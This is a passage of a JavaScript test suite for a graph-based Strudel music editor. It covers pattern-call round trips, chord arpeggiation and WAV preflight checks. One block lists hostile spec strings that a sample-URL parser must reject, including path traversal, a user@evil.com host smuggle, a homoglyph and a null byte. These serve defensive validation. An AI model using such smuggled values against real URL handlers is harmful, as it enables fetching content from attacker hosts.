    const src = notes ? N('notetext', { text: 'c3 e3 g3 b3' }) : N('sample', { name: 'bd sd hh*2' }), m = N(type, cleanParams(type, params)), out = N('output');
    if (notes) { const sy = N('synth', { wave: 'sawtooth' }); W(src, m); W(m, sy); W(sy, out); } else { W(m, out); g.wires.pop(); W(src, m); W(m, out); }
    normalize(g); return { g, m };
  };
  const cases = [
    ['mask', { pat: '1 0 1 1' }, true, 'note("c3 e3 g3 b3").mask("1 0 1 1").s("sawtooth")'],
    ['mask', { pat: '<0 1>' }, true, 'note("c3 e3 g3 b3").mask("<0 1>").s("sawtooth")'],
    ['chop', { n: 4, mode: 'chop' }, false, 's("bd sd hh*2").chop(4)'],
    ['chop', { n: 3, mode: 'striate' }, false, 's("bd sd hh*2").striate(3)'],
    ['loopat', { n: 2 }, false, 's("bd sd hh*2").loopAt(2)'],
    ['when', { pat: '<0 0 0 1>', fn: 'rev' }, true, 'note("c3 e3 g3 b3").when("<0 0 0 1>", rev).s("sawtooth")'],
    ['superimpose', { fn: 'up12' }, true, 'note("c3 e3 g3 b3").superimpose(x=>x.transpose(12)).s("sawtooth")'],
    ['off', { t: 0.125, fn: 'up7' }, true, 'note("c3 e3 g3 b3").off(0.125, x=>x.transpose(7)).s("sawtooth")'],
    ['jux', { width: 1, fn: 'rev' }, true, 'note("c3 e3 g3 b3").jux(rev).s("sawtooth")'],
    ['jux', { width: 0.5, fn: 'fast2' }, true, 'note("c3 e3 g3 b3").juxBy(0.5, x=>x.fast(2)).s("sawtooth")'],
    ['echo', { times: 3, time: 0.125, fb: 0.5 }, false, 's("bd sd hh*2").echo(3, 0.125, 0.5)'],
    ['iter', { n: 4, mode: 'iter' }, true, 'note("c3 e3 g3 b3").iter(4).s("sawtooth")'],
    ['iter', { n: 3, mode: 'iterBack' }, true, 'note("c3 e3 g3 b3").iterBack(3).s("sawtooth")'],
    ['addnotes', { pat: '<0 7>' }, true, 'note("c3 e3 g3 b3").add(note("<0 7>")).s("sawtooth")'],
    // seven more (batch 1 of the next ten): Segment, Linger, Hurry, Chunk, Inside/Outside, Press (Rolled was dropped: this Strudel version has no rolled)
    ['segment', { n: 6 }, true, 'note("c3 e3 g3 b3").segment(6).s("sawtooth")'],
    ['linger', { t: 0.25 }, true, 'note("c3 e3 g3 b3").linger(0.25).s("sawtooth")'],
    ['linger', { t: 0.5 }, true, 'note("c3 e3 g3 b3").linger(0.5).s("sawtooth")'],
    ['hurry', { n: 2 }, false, 's("bd sd hh*2").hurry(2)'],
    ['hurry', { n: 0.5 }, false, 's("bd sd hh*2").hurry(0.5)'],
    ['chunk', { n: 4, fn: 'up12', mode: 'chunk' }, true, 'note("c3 e3 g3 b3").chunk(4, x=>x.transpose(12)).s("sawtooth")'],
    ['chunk', { n: 2, fn: 'rev', mode: 'chunkBack' }, true, 'note("c3 e3 g3 b3").chunkBack(2, rev).s("sawtooth")'],
    ['inside', { n: 2, fn: 'rev', mode: 'inside' }, true, 'note("c3 e3 g3 b3").inside(2, rev).s("sawtooth")'],
    ['inside', { n: 2, fn: 'up7', mode: 'outside' }, true, 'note("c3 e3 g3 b3").outside(2, x=>x.transpose(7)).s("sawtooth")'],
    ['euclid', { pulses: 3, steps: 8, rot: 2, legato: 'off' }, true, 'note("c3 e3 g3 b3").euclidRot(3,8,2).s("sawtooth")'],
    ['euclid', { pulses: 5, steps: 8, rot: 0, legato: 'on' }, true, 'note("c3 e3 g3 b3").euclidLegato(5,8).s("sawtooth")'],
    ['euclid', { pulses: 3, steps: 8, rot: 1, legato: 'on' }, true, 'note("c3 e3 g3 b3").euclidLegatoRot(3,8,1).s("sawtooth")'],
    ['euclid', { pulses: 3, steps: 8, rot: 0, legato: 'off' }, true, 'note("c3 e3 g3 b3").euclid(3,8).s("sawtooth")'],
    ['palindrome', {}, true, 'note("c3 e3 g3 b3").palindrome().s("sawtooth")'],
    ['palindrome', {}, false, 's("bd sd hh*2").palindrome()'],
    ['press', { by: 0.5 }, true, 'note("c3 e3 g3 b3").pressBy(0.5).s("sawtooth")'],
    ['press', { by: 0.25 }, false, 's("bd sd hh*2").pressBy(0.25)'],
  ];
  for (const [type, params, notes, ref] of cases) {
    const { g, m } = build(type, params, notes), code = compile(g).code, tag = `${type} ${JSON.stringify(params)}`;
    const back = imp(code), bm = back.graph.nodes.find((n) => n.type === type);
    check(`${tag}: plays what the same call written by hand plays, and the code passes the guard`, (await evs(code)) === (await evs('$: ' + ref)) && !String(await evs(code)).startsWith('ERROR') && !gc(code));
    check(`${tag}: the code reads back into the same module with the same settings, nothing skipped`, !back.report.skipped.length && !!bm && Object.keys(params).every((k) => bm.params[k] === m.params[k]) && (await evs(compile(back.graph).code)) === (await evs(code)));
  }
  // order matters: Jux sets the pan and Echo the volume, so on a line that also sets them the calls stay as written
  let t = imp('$: note("c3 e3").s("sawtooth").pan(0.3).jux(rev)');
  check('Jux: on a line that also sets pan() it stays as written (the later call wins in Strudel), and plays the same', !t.report.skipped.length && !t.graph.nodes.some((n) => n.type === 'jux') && (await evs('$: note("c3 e3").s("sawtooth").pan(0.3).jux(rev)')) === (await evs(compile(t.graph).code)));
  t = imp('$: s("bd sd").gain(0.8).echo(3, 0.125, 0.5)');
  check('Echo: on a line that also sets gain() it stays as written, and plays the same', !t.report.skipped.length && !t.graph.nodes.some((n) => n.type === 'echo') && (await evs('$: s("bd sd").gain(0.8).echo(3, 0.125, 0.5)')) === (await evs(compile(t.graph).code)));
  t = imp('$: s("break").loopAt(2).chop(8)');
  check('Chop and Loop at: together on one line they stay as written (the order of the two calls matters), and play the same', !t.report.skipped.length && !t.graph.nodes.some((n) => n.type === 'chop' || n.type === 'loopat') && (await evs('$: s("break").loopAt(2).chop(8)')) === (await evs(compile(t.graph).code)));
  t = imp('$: note("c3 e3").s("sawtooth").when("<0 1>", x=>x.shape(.1).lpf(500))');
  check('When: a function that is not one of its choices stays as written, and plays the same', !t.report.skipped.length && !t.graph.nodes.some((n) => n.type === 'when') && (await evs('$: note("c3 e3").s("sawtooth").when("<0 1>", x=>x.shape(.1).lpf(500))')) === (await evs(compile(t.graph).code)));
  // order matters: Hurry sets the sample speed, and timing calls on a line that reads a continuous signal change what the signal is read at
  t = imp('$: s("bd sd").speed(2).hurry(2)');
  check('Hurry: on a line that also sets speed() it stays as written, and plays the same', !t.report.skipped.length && !t.graph.nodes.some((n) => n.type === 'hurry') && (await evs('$: s("bd sd").speed(2).hurry(2)')) === (await evs(compile(t.graph).code)));
  for (const line of ['$: note("c3 e3 g3 b3").gain(sine.range(.2,.9)).linger(0.5).s("sawtooth")', '$: note("c3 e3 g3 b3").s("sawtooth").gain(saw).segment(4)', '$: note("c3 e3 g3 b3").pan(sine).pressBy(0.25).s("sawtooth")']) {
    t = imp(line);
    check('Timing calls after a continuous signal stay as written, and play the same: ' + line.slice(4, 60), !t.report.skipped.length && !t.graph.nodes.some((n) => ['linger', 'segment', 'press'].includes(n.type)) && (await evs(line)) === (await evs(compile(t.graph).code)));
  }
  t = imp('$: note("c3 e3").press().s("sawtooth")');
  check('Press: press() is Press at 0.5, and plays the same', t.graph.nodes.some((n) => n.type === 'press' && n.params.by === 0.5) && (await evs('$: note("c3 e3").press().s("sawtooth")')) === (await evs(compile(t.graph).code)));
  for (const line of ['$: s("bd(3,8,2)")', '$: s("bd(3,8)").euclidRot(3,8,1)', '$: s("hh*8").euclidLegato(3,8)']) {
    t = imp(line);
    check('Euclid: rotations and held hits play the same after a round trip: ' + line.slice(4), !t.report.skipped.length && (await evs(line)) === (await evs(compile(t.graph).code)) && !String(await evs(line)).startsWith('ERROR'));
  }
  for (const line of ['$: s("bd sd hh*2").begin(0.25).end(0.75)', '$: s("break").chop(4).begin(0.5)', '$: s("break").begin(0.25).chop(4)', '$: s("break").loopAt(2).end(0.5)']) {
    t = imp(line);
    check('Sample begin/end: plays the same after a round trip, and next to a call that cuts the sample they stay as written: ' + line.slice(4), !t.report.skipped.length && (await evs(line)) === (await evs(compile(t.graph).code)) && !String(await evs(line)).startsWith('ERROR'));
  }
  t = imp('$: s("bd sd").begin(0.25).end(0.75)');
  check('Sample: begin and end become the Sample\'s own settings (start at 0.25, end at 0.75)', t.graph.nodes.some((n) => n.type === 'sample' && n.params.begin === 0.25 && n.params.end === 0.75));
  t = imp('$: s("break").chop(4).begin(0.5)');
  check('Sample: begin() after chop() is not folded into the Sample (the order of the two calls matters)', !t.graph.nodes.some((n) => n.type === 'sample' && n.params.begin === 0.5));
  for (const line of ['$: chord("<C Am>/2").voicing().s("piano")', '$: chord("<Bbm9 Fm9>/4").offset(-1).voicing().s("piano")', '$: chord("<C Am F G>").dict("lefthand").anchor("c5").octaves(2).voicing().s("piano")', '$: chord("<C Am>").mode("below:c5").voicing().s("piano")', '$: chord("<C Am>").mode("root:g2").voicing().s("piano")', '$: chord("<C Am>").mode("above:c4").voicing().s("piano")']) {
    t = imp(line);
    check('Chords: voicing settings and a slowdown after the turns play the same after a round trip: ' + line.slice(4, 78), !t.report.skipped.length && (await evs(line)) === (await evs(compile(t.graph).code)) && !String(await evs(line)).startsWith('ERROR'));
  }
  t = imp('$: chord("<C Am>").offset(-1).mode("root:g2").voicing().s("piano")');
  check('Chords: offset and a root mode become the Chord Sequencer\'s own settings', t.graph.nodes.some((n) => n.type === 'chords' && n.params.offset === -1 && n.params.voice === 'root:g2'));
  t = imp('$: chord("<C Am>").anchor("<c5 e5>").voicing().s("piano")');
  check('Chords: an anchor that is a pattern, not a plain note name, keeps the whole line as written, and plays the same', !t.report.skipped.length && t.graph.nodes.some((n) => n.type === 'codesource') && !t.graph.nodes.some((n) => n.type === 'chords') && (await evs('$: chord("<C Am>").anchor("<c5 e5>").voicing().s("piano")')) === (await evs(compile(t.graph).code)) && !String(await evs(compile(t.graph).code)).startsWith('ERROR'));
  // 0008: Codex's counterexamples. Each line imports, and the code it compiles to must play exactly what the original line plays (a line kept as written passes too).
  {
    const V = '"0.2 0.8 0.4 0.6"', B = 'note("c3 e3 g3 b3").s("sawtooth")';
    const lines = ['$: chord("<C Am>").voicing().mode("root:c2").s("piano")', '$: chord("<C Am>").voicing().offset(2).s("piano")', '$: chord("<C Am>").voicing().mode("above:c4").s("piano")', '$: chord("<C Am>").voicing().anchor("c5").s("piano")', '$: chord("<C Am>").voicing().dict("lefthand").s("piano")', '$: chord("<C Am>").offset(1).voicing().mode("below:c4").s("piano")',
      `$: ${B}.palindrome().velocity(${V})`, `$: ${B}.linger(.5).velocity(${V})`, `$: ${B}.hurry(2).velocity(${V})`, `$: ${B}.chunk(4,rev).velocity(${V})`, `$: ${B}.chunkBack(4,rev).velocity(${V})`, `$: ${B}.inside(2,rev).velocity(${V})`, `$: ${B}.outside(2,rev).velocity(${V})`, `$: ${B}.euclidLegatoRot(3,8,2).velocity(${V})`, `$: ${B}.velocity(${V}).palindrome()`,
      `$: ${B}.linger(1/3)`, `$: ${B}.hurry(4/3)`, `$: ${B}.pressBy(1/3)`, '$: s("bd sd").begin(1/3).end(2/3)', `$: ${B}.linger(1/16)`, '$: s("bd sd").begin(.25).end(.75)', `$: ${B}.linger(.25)`, `$: ${B}.pressBy(.25)`];
    const bad = [];
    for (const line of lines) { const t = imp(line), a = await evs(line), b = await evs(compile(t.graph).code); if (String(a).startsWith('ERROR') || a !== b) bad.push(line.slice(3, 90)); }
    check('0008 F1-F3: voicing settings after voicing(), step velocities after an order-changing call, and fractions the module would round all play the same after import' + (bad.length ? ' ' + JSON.stringify(bad) : ''), bad.length === 0);
    check('0008 F1: a chord line with a voicing setting after voicing() stays one Code source, and one with it before still becomes the Chord Sequencer', imp('$: chord("<C Am>").voicing().mode("root:c2").s("piano")').graph.nodes.some((n) => n.type === 'codesource') && imp('$: chord("<C Am>").mode("root:c2").voicing().s("piano")').graph.nodes.some((n) => n.type === 'chords'));
    check('0008 F3: a plain quarter still becomes a Linger module, a third does not', imp(`$: ${B}.linger(.25)`).graph.nodes.some((n) => n.type === 'linger') && !imp(`$: ${B}.linger(1/3)`).graph.nodes.some((n) => n.type === 'linger'));
    // F6: values outside what the engine can take are held to the dial, at the graph boundary
    const { checkBoard: cb } = await import('../src/share.js'), { queryEvents: qe } = await import('../src/snapshot.js');
    const wrong = [];
    for (const [type, params] of [['linger', { t: -0.5 }], ['chunk', { n: -2, fn: 'up12', mode: 'chunk' }], ['segment', { n: -2 }], ['inside', { n: 0, fn: 'rev', mode: 'inside' }], ['press', { by: 1.5 }], ['hurry', { n: -1 }]]) {
      const { g } = build(type, params), r = cb(JSON.parse(JSON.stringify(g)));
      let ok = !r.error; if (ok) { try { await qe(r.code, { to: 2 }); } catch { ok = false; } }
      if (!ok) wrong.push(type);
    }
    check('0008 F6: a Linger, Chunk, Segment, Inside, Press or Hurry value outside the dial is held to it by the graph check, and the board plays' + (wrong.length ? ' ' + JSON.stringify(wrong) : ''), wrong.length === 0);
    // F7: Segment samples, it does not multiply
    check('0008 F7: segment(64) on a pattern that already has 64 hits is allowed (it plays 64, not 4,096), and so are a chord and a gap pattern', gc('$: s("bd*64").segment(64)') === null && gc('$: s("bd*64").seg(64)') === null && gc('$: note("[c3,e3,g3]").segment(8)') === null && gc('$: s("bd ~").segment(8)') === null);
    check('0008 F7: segment still counts: a busy pattern at a high count past the limit is refused, with a message that calls it an estimate', typeof gc('$: s("hh*2000").segment(8)') === 'string' && /estimate/.test(gc('$: s("hh*2000").segment(8)')) && typeof gc('$: s("bd*4").fast(2000).segment(64)') === 'string');
    // Arpeggiate: "up" and "down" were fixed at 3 notes, so a 4-note chord lost its top note; the chord-notes knob sizes them
    { const mk = (style, size) => { const g = eg(), N = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (a, b) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port: 'in' } });
        const src = N('notetext', { text: '[c3,e3,g3,b3]' }), a = N('arp', cleanParams('arp', { style, size })), sy = N('synth', { wave: 'sawtooth' }), o = N('output'); W(src, a); W(a, sy); W(sy, o); normalize(g); return compile(g).code; };
      const notes = async (code) => String(await evs(code)).split('|').length;
      const four = [await notes(mk('0 1 2', 4)), await notes(mk('2 1 0', 4)), await notes(mk('0 1 2 1', 4))], three = await notes(mk('0 1 2', 3));
      check('Arpeggiate: with the chord-notes knob at 4, up and down play all four notes (and up and down plays six), at 3 the text is the same as before', four[0] === 4 * 8 && four[1] === 4 * 8 && four[2] === 6 * 8 && /\.arp\("0 1 2"\)/.test(mk('0 1 2', 3)) && three === 3 * 8); }
    // Arpeggiate after a Chord Sequencer: Strudel's default voicing is 4 or 5 notes with doublings (C = E3 C4 E4 G4 C5), so "up" repeated E and never played G
    { const build = (tones, syms) => { const g = eg(), N = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (a, b) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port: 'in' } });
        const ch = N('chords', { mode: 'turns', steps: syms.length }); ch.params.cells = syms.map((sym) => ({ sym, d: null, len: 1 })); const a = N('arp', cleanParams('arp', { style: '0 1 2', size: 3, tones })), sy = N('synth', { wave: 'sawtooth' }), o = N('output'); W(ch, a); W(a, sy); W(sy, o); normalize(g); return compile(g).code; };
      const own = build('own', ['C']), full = build('voicing', ['C']);
      check('Arpeggiate after a Chord Sequencer uses the chord\'s own notes (dict legacy); "the full voicing" keeps the default list', /\.dict\("legacy"\)/.test(own) && !/\.dict\(/.test(full));
      const ownNotes = String(await evs(own)), fullNotes = String(await evs(full));
      const firstCycle = (t) => t.split('|').filter((x) => /^0-/.test(x) || /^1\/3-|^2\/3-/.test(x)).map((x) => (x.match(/"note":"([^"]+)"/) || [])[1]);
      check('Arpeggiate "up" on a C chord plays E, G, C (the chord\'s own notes) where the full voicing plays E3 C4 E4 and misses G: ' + firstCycle(ownNotes) + ' / ' + firstCycle(fullNotes), /^E.,G.,C.$/.test(String(firstCycle(ownNotes))) && /^E.,C.,E.$/.test(String(firstCycle(fullNotes))));
      const { importStrudel } = await import('../src/importer.js');
      const imp = importStrudel('chord("C").voicing().arp("0 1 2")');
      check('importing chord().voicing().arp() keeps the default list (so the imported board plays what the code played)', imp.graph.nodes.find((n) => n.type === 'arp')?.params.tones === 'voicing' && !/\.dict\(/.test(compile(imp.graph).code)); }
    // Arpeggiate: the notes follow each chord (a triad gets 3, a seventh 4), and chords the legacy list does not have keep the default list so they are never silent
    { const buildSyms = (style, syms, tones = 'own') => { const g = eg(), N = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (a, b) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port: 'in' } });
        const ch = N('chords', { mode: 'turns', steps: syms.length }); ch.params.cells = syms.map((sym) => ({ sym, d: null, len: 1 })); const a = N('arp', cleanParams('arp', { style, size: 3, tones })), sy = N('synth', { wave: 'sawtooth' }), o = N('output'); W(ch, a); W(a, sy); W(sy, o); normalize(g); return compile(g).code; };
      const perCycle = async (code) => { const c = {}; String(await evs(code)).split('|').filter(Boolean).forEach((x) => { const b = x.split('-')[0].split('/'); const cy = Math.floor(Number(b[0]) / Number(b[1] || 1) + 1e-9); c[cy] = (c[cy] || 0) + 1; }); return [0, 1, 2, 3].map((i) => c[i] || 0).join(','); };
      const mixed = buildSyms('0 1 2', ['C', 'Am7', 'F', 'G7']), ud = buildSyms('0 1 2 1', ['C', 'Am7', 'F', 'G7']), dn = buildSyms('2 1 0', ['C', 'Am7']), same = buildSyms('0 1 2', ['C', 'Am', 'F', 'G']);
      const counts = [await perCycle(mixed), await perCycle(ud), await perCycle(dn)];
      check('Arpeggiate "chord notes from the chord": up plays 3, 4, 3, 4 notes over C, Am7, F, G7; up and down plays 4, 6, 4, 6 [' + counts.join(' | ') + ']', counts[0] === '3,4,3,4' && counts[1] === '4,6,4,6' && counts[2].startsWith('3,4,'));
      check('Arpeggiate: chords that are all triads write the plain pattern (no <...> list), mixed chords write one entry per cycle', /\.arp\("0 1 2"\)/.test(same) && /\.arp\("<\[0 1 2\] \[0 1 2 3\] \[0 1 2\] \[0 1 2 3\]>"\)/.test(mixed));
      const sus = buildSyms('0 1 2', ['Csus', 'F6']);
      check('Arpeggiate: a progression with sus or 6 chords keeps the default list (the legacy list has none, so those chords would be silent) and still plays', !/\.dict\(/.test(sus) && String(await evs(sus)).split('|').filter(Boolean).length >= 3);
      const { LEGACY_NOTES } = await import('../src/chords.js'); const odd = [];
      for (const q of Object.keys(LEGACY_NOTES)) { const n = String(await evs(`$: chord("C${q}").dict("legacy").voicing().s("sawtooth")`)).split('|').filter(Boolean).length; if (n / 1 !== LEGACY_NOTES[q] * 1 && n !== LEGACY_NOTES[q] * 8) odd.push(q + ':' + n); }
      check('the legacy note counts used by Arpeggiate match real Strudel' + (odd.length ? ' [' + odd.join(' ') + ']' : ''), odd.length === 0); }
    // Arpeggiate on a source that gives one note at a time repeats that note: say so (compile issue and import note), and stay quiet when it is a chord
    { const { importStrudel } = await import('../src/importer.js'); const hintFor = (src) => { const r = importStrudel(src), c = compile(r.graph); return { note: r.report.notes.some((t) => /one note at a time/.test(t)), issue: c.issues.some((i) => /nothing to spread/.test(i.msg)) }; };
      const one = hintFor('$: note("<g3@4 d3@4>").arp("0 [1 2]").s("gm_cello")'), chordY = hintFor('$: note("<[g3,b3,d4]@4 [d3,f#3,a3]@4>").arp("0 [1 2]").s("gm_cello")'), voic = hintFor('$: chord("<C Am7>").voicing().arp("0 1 2 1").s("piano")');
      check('Arpeggiate on a single-note melody gets a hint on import and from the compiler; on a chord line or a voiced Chord Sequencer it does not ' + JSON.stringify([one, chordY, voic]), one.note && one.issue && !chordY.note && !chordY.issue && !voic.note && !voic.issue); }
    // Sample Source, step 1: the shared parser for github:OWNER/REPO@REF/PATH/FILE.wav (design revision 2, 0013 F1/F3)
    { const { parseSampleSpec, sampleName, isSampleName } = await import('../src/samplesource.js'), C = 'a'.repeat(40);
      const good = ['github:owner/repo@main/tone.wav', `github:owner/repo@${C}/sounds/kick.WAV`, 'github:a-b/c_d@v1.2/x/y/z/a/b/c.wav'];
      const hostile = ['github:allowed/repo@../evil/main/tone.wav', 'github:owner/repo@./tone.wav', 'github:owner/repo@main/../tone.wav', 'github:trusted/..@attacker/repo/main/tone.wav', 'github:../repo@main/tone.wav', 'github:owner/repo@main/%2e%2e/tone.wav',
        'github:owner/repo@main//tone.wav', 'github:owner/repo@main/tone.wav?x=1', 'github:owner/repo@main/tone.wav#a', 'github:owner/repo@main/' + 'a'.repeat(61) + '.wav', 'github:owner/repo@main/a/b/c/d/e/f/g.wav',
        'github:owner/repo@main/tоne.wav', 'github:owner/repo@main/tone.wav.', 'github:owner/repo@main/tone.mp3', 'github:owner/repo@main/tone', 'github:owner/repo/main/tone.wav', 'github:owner/repo@a@b/tone.wav',
        'github:user@evil.com/repo@main/tone.wav', 'github:owner/repo@main/a\\b.wav', 'https://raw.githubusercontent.com/owner/repo/main/tone.wav', 'github:owner/repo', 'github:owner/repo@main', ' github:owner/repo@main/tone.wav', 'github:owner/repo@main/tone.wav ', 'github:owner\u0000/repo@main/tone.wav', 'github:owner/repo@main/' + 'a/'.repeat(5) + 'b.wav' + 'x'.repeat(300), 42, null];
      const okAll = good.every((x) => parseSampleSpec(x).ok), badOnes = hostile.filter((x) => parseSampleSpec(x).ok);
      check('Sample Source parser accepts the three valid forms and rejects ' + hostile.length + ' hostile ones' + (badOnes.length ? ' [accepted: ' + badOnes.join(' | ') + ']' : ''), okAll && badOnes.length === 0);
      const pr = parseSampleSpec(good[1]);
      check('Sample Source parser builds exactly the address the pieces name, marks a 40-hex ref as pinned and a branch as can-change', pr.url === `https://raw.githubusercontent.com/owner/repo/${C}/sounds/kick.WAV` && pr.pinned && !parseSampleSpec(good[0]).pinned && parseSampleSpec(good[0]).identity === 'owner/repo');
      check('Sample Source: a pack form (github:user/repo[/branch]) fails the file parser, and a file form fails the pack parser', !parseSampleSpec('github:user/repo').ok && !parseSampleSpec('github:user/repo/main').ok && !(await import('../src/packs.js')).validPack(good[0]));
      const n1 = await sampleName(good[0]), n2 = await sampleName(good[1]);
      check('Sample Source names are pbsrc_ plus 64 hex, differ per spec, are stable, and a bad spec has none', isSampleName(n1) && isSampleName(n2) && n1 !== n2 && n1 === await sampleName(good[0]) && (await sampleName('github:x/../y')) === null && !isSampleName('pbsrc_deadbeef')); }
    // Sample Source, step 2: the WAV header is read and judged before any decoding (0013 F2)
    { const { wavPreflight } = await import('../src/samplesource.js');
      const wav = ({ ch = 1, rate = 44100, bits = 16, seconds = 1, format = 1, dataSize = null, extra = 0 } = {}) => { const ba = ch * bits / 8, n = Math.round(seconds * rate) * ba, real = Math.min(n, 4096), b = new Uint8Array(44 + real + extra), dv = new DataView(b.buffer); const w4 = (o, t) => [...t].forEach((c, i) => { b[o + i] = c.charCodeAt(0); });
        w4(0, 'RIFF'); dv.setUint32(4, 36 + n, true); w4(8, 'WAVE'); w4(12, 'fmt '); dv.setUint32(16, 16, true); dv.setUint16(20, format, true); dv.setUint16(22, ch, true); dv.setUint32(24, rate, true); dv.setUint32(28, rate * ba, true); dv.setUint16(32, ba, true); dv.setUint16(34, bits, true); w4(36, 'data'); dv.setUint32(40, dataSize ?? n, true); return b; };
      // a header can claim more audio than the file holds: only the bytes that are there count, and a claim beyond the caps is judged on what is present
      const r1 = wavPreflight(wav({ seconds: 4096 / 2 / 44100 })), long = wavPreflight(Object.assign(wav({ seconds: 120 }), {})), big = wavPreflight(wav({ ch: 2, rate: 96000, seconds: 59 }));
      const full = (o) => { const h = wav(o), n = Math.round((o.seconds || 1) * (o.rate || 44100)) * (o.ch || 1) * ((o.bits || 16) / 8); const b = new Uint8Array(44 + Math.min(n, 5 * 1024 * 1024 - 100)); b.set(h.subarray(0, 44)); return b; };
      const fits = wavPreflight(full({ seconds: 5 })), tooLong = wavPreflight(full({ seconds: 61, rate: 8000, bits: 8 })), tooBig = wavPreflight(full({ ch: 2, rate: 8000, bits: 16, seconds: 59 }));
      check('WAV preflight: a short mono file passes with its size worked out; a 61 s file, a file too large once decoded, a 3-channel file, a compressed format, a bad header and a truncated header are refused before decoding' + ' ' + JSON.stringify([r1.ok, fits.ok && fits.decodedBytes, tooLong.why, tooBig.why, wavPreflight(wav({ ch: 3 })).why, wavPreflight(wav({ format: 2 })).why, wavPreflight(new Uint8Array(10)).why]),
        r1.ok && fits.ok && fits.seconds === 5 && !tooLong.ok && /60 seconds|larger/.test(tooLong.why) && !tooBig.ok && !wavPreflight(wav({ ch: 3 })).ok && !wavPreflight(wav({ format: 2 })).ok && !wavPreflight(new Uint8Array(10)).ok && !wavPreflight(new Uint8Array(100)).ok && !wavPreflight(new Uint8Array(6 * 1024 * 1024)).ok);
      check('WAV preflight: a header that claims a huge data size in a tiny file is judged on the bytes present, not the claim', wavPreflight(wav({ seconds: 0.05, dataSize: 0xffffffff })).ok); }
    // The Melody Sequencer's side map drew notes the grid and the sound do not have (a note held under an earlier step's length, parts held inside a split step)
    { const { playedNotes, heldSteps } = await import('../src/modules.js'), E = (n, len = 1, extra = {}) => ({ n, d: null, len, ...extra });
      const node = (cells) => ({ params: { cells, steps: cells.length } });
      const held = node([E('c4', 4), E('d3'), E('d3'), E('g3'), E('e3')]);
      const pn = playedNotes(held, false).map((a) => a.join('+')).join(' ');
      check('side map: step 1 holds c4 for 4 steps, so the d3 d3 g3 under it are not drawn, and e3 after it is [' + pn + ']', pn === 'c4    e3' && [...heldSteps(held.params.cells, 5, false, true)].join() === '1,2,3');
      const restLen = node([E(null, 4), E('d3'), E('d3')]);
      check('side map: a rest with a length is still one step, so the notes after it are drawn (the compiler writes them)', playedNotes(restLen, false).map((a) => a.join('+')).join(' ') === ' d3 d3');
      const split = node([E(null, 1, { x: 'sub4', sub: [E('c3', 2), E('e3'), E('g3'), E('b3')] })]);
      check('side map: in a split step a part held over the next part hides that part', playedNotes(split, false)[0].join() === 'c3,g3,b3');
      const full = node([E('c3'), E('d3'), E('e3')]); full.params.steps = 2;
      check('side map: steps past the step count are not drawn', playedNotes(full, false).length === 2); }
    // Melody Sequencer: a module can be dragged taller and then shows more note rows (nr), counted down from the top of the octave window, so the notes already on screen stay put
    { const { cleanGraph } = await import('../src/validate.js'), { pitchModel, noteRank, cellNotes } = await import('../src/modules.js'), mel = (nr, type = 'melody') => { const n = mn(type, 0, 0, {}); n.nr = nr; const g = { v: 1, nodes: [n], wires: [] }; const c = cleanGraph(g); return (c.graph?.nodes ?? c.nodes)[0]; };
      const r = [mel(25)?.nr, mel(25.4)?.nr, mel(4)?.nr, mel(62)?.nr, mel('x')?.nr, mel(25, 'rhythm')?.nr];
      check('nr: kept for a melody from 5 to 61 rows (whole numbers), dropped when outside, not a number, or on another module [' + r.join(',') + ']', r[0] === 25 && r[1] === 25 && r[2] === undefined && r[3] === undefined && r[4] === undefined && r[5] === undefined);
      const d = pitchModel(null, 3), t = pitchModel(null, 3, 25), same = [0, 1, 2, 3].every((i) => t.pitchAt(24 - i) === d.pitchAt(12 - i));
      check('more rows add notes at the bottom: 13 rows is c3 to c4 as before, 25 rows is c2 to c4 with the same top notes, and C rows are marked ' + d.pitchAt(0) + '/' + d.pitchAt(12) + ' ' + t.pitchAt(0) + '/' + t.pitchAt(24), d.rows === 13 && d.pitchAt(0) === 'c3' && d.pitchAt(12) === 'c4' && t.rows === 25 && t.pitchAt(0) === 'c2' && t.pitchAt(24) === 'c4' && same && t.root(0) && t.root(12) && t.root(24) && !t.root(1) && t.oct(0) === 2 && t.oct(12) === 3 && t.oct(24) === 4);
      check('flat note names are read as their sharps: the grid has a row for eb2 (d#2) and ranks it, it does not drop to the bottom', noteRank('eb2') === noteRank('d#2') && noteRank('bb1') === noteRank('a#1') && cellNotes({ n: ['eb2', 'g2'] }).join() === 'd#2,g2');
      check('rows are held to what exists: no lower than C0 (octave 1 allows 25), at least 5, and 1000 asks for the most that fits', pitchModel(null, 1, 1000).rows === 25 && pitchModel(null, 5, 3).rows === 5 && pitchModel(null, 5, 1000).rows === 61 && pitchModel(null, 1, 1000).pitchAt(0) === 'c0');
      const k = { root: 'C', scale: 'major' }, dk = pitchModel(k, 3), tk = pitchModel(k, 3, 22);
      check('with a key, rows count scale degrees: the default is the scale plus the top note (8 for major) and 22 rows add two more octaves of degrees below, root rows marked', dk.rows === 8 && tk.rows === 22 && tk.pitchAt(21) === dk.pitchAt(7) && tk.root(21) && tk.root(14) && tk.root(7) && !tk.root(8) && tk.oct(21) === 4 && tk.oct(0) === 1); }
    // Sample Source, step 3: the source manager (consent, bounded fetch, preflight, one decode at a time, registration) with fake fetch, decoder and registry
    { const { createSourceManager, MANAGER_LIMITS, sampleName } = await import('../src/samplesource.js');
      const SHA = 'a'.repeat(40), SHA2 = 'b'.repeat(40), pinned = `github:o/r@${SHA}/k.wav`, pinned2 = `github:o/r@${SHA2}/k.wav`, branch = 'github:o/r@main/k.wav';
      const wav = (n = 800) => { const b = new Uint8Array(44 + n), dv = new DataView(b.buffer), w4 = (o, t) => [...t].forEach((c, i) => { b[o + i] = c.charCodeAt(0); }); w4(0, 'RIFF'); dv.setUint32(4, 36 + n, true); w4(8, 'WAVE'); w4(12, 'fmt '); dv.setUint32(16, 16, true); dv.setUint16(20, 1, true); dv.setUint16(22, 1, true); dv.setUint32(24, 8000, true); dv.setUint32(28, 8000, true); dv.setUint16(32, 1, true); dv.setUint16(34, 8, true); w4(36, 'data'); dv.setUint32(40, n, true); return b; };
